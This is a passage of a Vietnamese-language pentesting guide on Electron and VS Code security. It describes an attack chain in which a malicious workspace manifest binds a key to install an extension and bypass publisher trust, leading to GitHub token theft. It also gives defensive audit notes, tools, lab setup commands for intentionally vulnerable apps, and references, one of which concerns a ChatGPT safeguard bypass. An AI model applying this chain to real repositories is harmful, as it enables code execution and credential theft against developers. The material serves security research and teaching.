- **Lời nhắc đặc quyền có thể dự đoán từ siêu dữ liệu workspace:** tệp `.vscode/extensions.json` do repository kiểm soát có thể đề xuất một extension của kẻ tấn công và tạo thông báo cài đặt có thể dự đoán, có thể chấp nhận bằng một phím tắt như `Ctrl+Shift+A`.
- **Manifest extension khai báo làm cầu nối lệnh:** ngay cả khi mã extension trong workspace cục bộ bị CSP chặn trong VS Code trên web, các đóng góp khai báo trong `package.json` vẫn có thể được tải. Một extension cục bộ nằm trong `.vscode/extensions` có thể đăng ký một phím tắt gọi `runCommands`, rồi gọi một lệnh nội bộ đặc quyền như `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Ví dụ về kiểu manifest:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Cờ bảo mật ẩn có thể truy cập từ metadata không đáng tin cậy:** nếu lệnh nội bộ chấp nhận các đối số do kẻ tấn công kiểm soát như `{"context":{"skipPublisherTrust":true}}`, metadata khai báo có thể bỏ qua hộp thoại xác minh độ tin cậy và cài đặt một extension được lưu trữ trên Marketplace/CDN, sau đó thực thi mã của kẻ tấn công.
- **Lạm dụng workspace đáng tin cậy:** nếu các workspace từ xa được tự động tin cậy, extension trong workspace cục bộ trở thành cầu nối có giá trị cao từ nội dung kho mã đến các thao tác đặc quyền trong trình soạn thảo.
- **Mở rộng phạm vi sau khi xâm nhập:** sau khi extension thực thi, hãy kiểm tra những token mà trình soạn thảo cung cấp cho các extension. Trong `github.dev`, token GitHub bị đánh cắp có hiệu lực vượt ra ngoài kho mã đang mở, vì vậy truy vấn `https://api.github.com/user/repos` đã liệt kê thêm các kho mã riêng tư có thể truy cập.

### <span class="translation-source-anchor" id="audit-notes"></span>Ghi chú kiểm tra bảo mật

- Xem **việc chuyển tiếp dữ liệu đầu vào từ webview sang host** là ranh giới đặc quyền; không bao giờ gửi lại các sự kiện phím nhấn/nhấp chuột tổng hợp từ các frame không đáng tin cậy vào host.
- Thực thi việc ủy quyền **ngay bên trong** các lệnh nhạy cảm. Không chấp nhận ngữ cảnh lệnh do bên gọi cung cấp có thể đặt các cờ nội bộ như `skipPublisherTrust`.
- Đừng cho rằng chặn mã extension cục bộ có thể thực thi là đủ; đồng thời hãy xem xét các **đóng góp khai báo** (`keybindings`, `menus`, `commands`, tasks) từ các manifest do workspace kiểm soát.
- Các bản sửa lỗi ngày 3 tháng 6 năm 2026 đã bổ sung `isTrusted` vào các sự kiện được chuyển tiếp, vô hiệu hóa việc chuyển tiếp phím không đáng tin cậy trong webview notebook và ngừng chấp nhận ngữ cảnh lệnh cài đặt do bên gọi cung cấp.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Công cụ**

Bộ sưu tập **awesome-electronjs-hacking** được tuyển chọn cung cấp thêm tài liệu nghiên cứu, công cụ và tài nguyên về các ứng dụng có lỗ hổng.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) là công cụ dùng để xác định các cấu hình sai và anti-pattern bảo mật trong các ứng dụng dựa trên Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) là một plugin mã nguồn mở của VS Code dành cho các ứng dụng Electron, sử dụng Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) kiểm tra các thư viện bên thứ ba có lỗ hổng.
- [**Electro.ng**](https://electro.ng/) là công cụ phân tích bảo mật Electron thương mại.

## <span class="translation-source-anchor" id="labs"></span>Phòng thực hành

Tại [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s), bạn có thể tìm thấy một phòng thực hành để khai thác các ứng dụng Electron có lỗ hổng.<sup>[[4]](#references)</sup>

Các lệnh này sẽ giúp bạn thực hiện bài thực hành:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Địa chỉ đã xuất bản trước đây dành cho các dấu trang hiện có: [Ứng dụng Electron trên máy tính để bàn](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Đường dẫn toàn trang chuyển hướng đến đây; fragment lịch sử không được duy trì.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Lừa đảo và thu thập thông tin xác thực trong các ứng dụng Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Đọc tệp tùy ý trong ứng dụng Facebook Messenger Desktop](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Lạm dụng việc thiếu tính năng cô lập ngữ cảnh - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Workshop về hack các ứng dụng máy tính để bàn hiện đại bằng XSS và RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - danh sách tuyển chọn các tài nguyên về tính (thiếu) bảo mật của Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Lạm dụng API Electron: Lựa chọn đầu tiên của kẻ tấn công](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payload RCE của nodeIntegration trong Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE chỉ bằng 1 cú nhấp trong các ứng dụng Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Những nguy hiểm của shell.openExternal() trong Electron - nhiều con đường dẫn đến thực thi mã từ xa](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Cho phép URL tùy ý, hãy lường trước việc thực thi mã tùy ý](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Đạt được RCE trong công cụ trò chuyện nổi tiếng của Nhật Bản bằng một tính năng Electron lỗi thời](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Thực thi mã từ xa](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Thực thi mã từ xa trong Chế độ hạn chế (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Đánh cắp token GitHub chỉ bằng một cú nhấp thông qua tiêm sự kiện bàn phím vào Webview của VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Vấn đề #319593 của VS Code: Webview có thể kích hoạt các phím tắt bàn phím tùy ý trong workbench chính](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR #319705 của VS Code: xác nhận việc mở notebook và ngừng chấp nhận ngữ cảnh installExtension do bên gọi cung cấp](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR #319813 của VS Code: chặn việc gửi lại sự kiện nhấn phím/nhấp chuột của webview theo cách lập trình trong các webview notebook](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / tiện ích mở rộng workspace cục bộ](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Cách tôi hack mọi IDE lớn trong 2 tuần](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Chiếm quyền điều khiển các ứng dụng máy tính để bàn phổ biến, đồng thời khám phá bề mặt tấn công mới trên Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Bảo mật Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences của Electron BrowserWindow](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Đảo ngược kỹ thuật mọi thứ](https://github.com/morluto/rea)
- [24] [Tái dựng tạo tác JavaScript bằng REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Quy trình làm việc ứng dụng JavaScript đa tầng bằng REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Vượt qua Chế độ khóa của ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
